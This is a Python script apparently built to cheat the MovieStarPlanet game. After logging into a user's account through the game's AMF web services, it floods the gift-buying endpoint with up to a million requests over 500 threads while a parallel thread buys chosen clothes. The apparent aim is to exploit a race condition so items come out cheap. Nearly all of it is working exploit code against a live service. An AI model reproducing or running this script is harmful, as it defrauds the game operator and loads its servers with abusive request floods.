from concurrent.futures import ThreadPoolExecutor
import os
import threading
import time
from msp import send_amf, ticket_header, gen_session_id

print("----- ! If you do more than 20 gifts today please don't use the tool ! ------")
CLOTHES_ID = input("CLOTHES ID TO BUY MORE CHEAP: ")
COLORS = input("COLORS (format ex : 0x00000,0x00000): ")
TIMES = input("HOW MANY I BUY THIS CLOTHES: ")
clothes = []
for i in range(int(TIMES)):
    clothes.append({
        'ClothesId': int(CLOTHES_ID),
        'y': 0,
        'IsWearing': 0,
        'ActorId': 3,
        'Color': COLORS,
        'ActorClothesRelId': 0,
        'x': 0
    })


USERNAME = input("USERNAME: ")
PASSWORD = input("PASSWORD: ")
SERVER = input("SERVER: ")

# Call the login method and retrieve the response
code, resp = send_amf(
    SERVER,
    "MovieStarPlanet.WebService.User.AMFUserServiceWeb.Login", 
    [
        USERNAME,
        PASSWORD,
        [],
        None,
        None,
        "MSP1-Standalone:XXXXXX"
    ],
    gen_session_id()
)

# Check if login was successful
status = resp.get('loginStatus', {}).get('status')
if status != "Success":
    print(f"Login failed, status: {status}")
    quit()

# Retrieve the auth ticket and actor ID from the login response
ticket = resp['loginStatus']['ticket']
actor_id = resp['loginStatus']['actor']['ActorId']

USERNAMEACHAT = input("LOOK PURCHASE USERNAME: ")

cdd, aid = send_amf(
    SERVER,
    "MovieStarPlanet.WebService.UserSession.AMFUserSessionService.GetActorIdFromName", 
    [
        USERNAMEACHAT
    ],
    gen_session_id()
)

actorid = int(aid)

code, resp = send_amf(
    SERVER,
    "MovieStarPlanet.WebService.Looks.AMFLookService.GetLooksForActor", 
    [
        ticket_header(ticket),
        actorid,
        actor_id,
        "id",
        0,
        10
    ],
    gen_session_id()
)

lookid = int(resp['items'][0]['LookId'])

gift_id = -1

gift_code, gift_resp = send_amf(
    SERVER,
    "MovieStarPlanet.WebService.Gifts.AMFGiftsService+Version2.GetGiftsNewPaged",
    [
        ticket_header(ticket),
        actor_id,
        0,
        200
    ],
    gen_session_id()
)
for gift in gift_resp['Items']:
    if gift['ClothesId'] == 30217:
        gift_id = gift['GiftId']
if gift_id < 0:
    _, wish_resp = send_amf(
        SERVER,
        "MovieStarPlanet.WebService.Gifts.AMFGiftsService+Version2.AddItemToWishlist",
        [
            ticket_header(ticket),
            [30217],
            ["skincolor"]
        ],
    gen_session_id()
    )
    if wish_resp != 0:
        print('Please remove some items from your wish list !')
        os._exit(0)
    gift_code, gift_resp = send_amf(
        SERVER,
        "MovieStarPlanet.WebService.Gifts.AMFGiftsService+Version2.GetWishListPaged",
        [
            ticket_header(ticket),
            actor_id,
            0,
            200
        ],
    gen_session_id()
    )
    for gift in gift_resp['Items']:
        if gift['ClothesId'] == 30217:
            gift_id = gift['GiftId']
print(gift_id)
def resend():
    try:
        c, s =send_amf(
            SERVER,
            "MovieStarPlanet.WebService.Gifts.AMFGiftsService+Version2.BuyGift",
            [
                ticket_header(ticket), 
                actor_id,
                1,
                int(gift_id),
                "gr"
            ],
            gen_session_id()
        )
        if c != 200:
            print(c)
    except Exception as e:
        return
def buyclo():
    time.sleep(3)
    for i in range(1):
        try:
            send_amf(
                        SERVER,
                        "MovieStarPlanet.WebService.Spending.AMFSpendingService.BuyClothes",
                        [
                            ticket_header(ticket), 
                            int(actor_id), 
                            clothes,
                            lookid
                        ],
            gen_session_id()
                    )
            time.sleep(2)
        except:
            continue
    time.sleep(2)
    print("Finish to purchase your clothes !")
    os._exit(0)
threading.Thread(target=buyclo).start()
while True:
    with ThreadPoolExecutor(max_workers=500) as executor:
        futures = [executor.submit(resend) for _ in range(1000000)]

        for future in futures:
            future.result()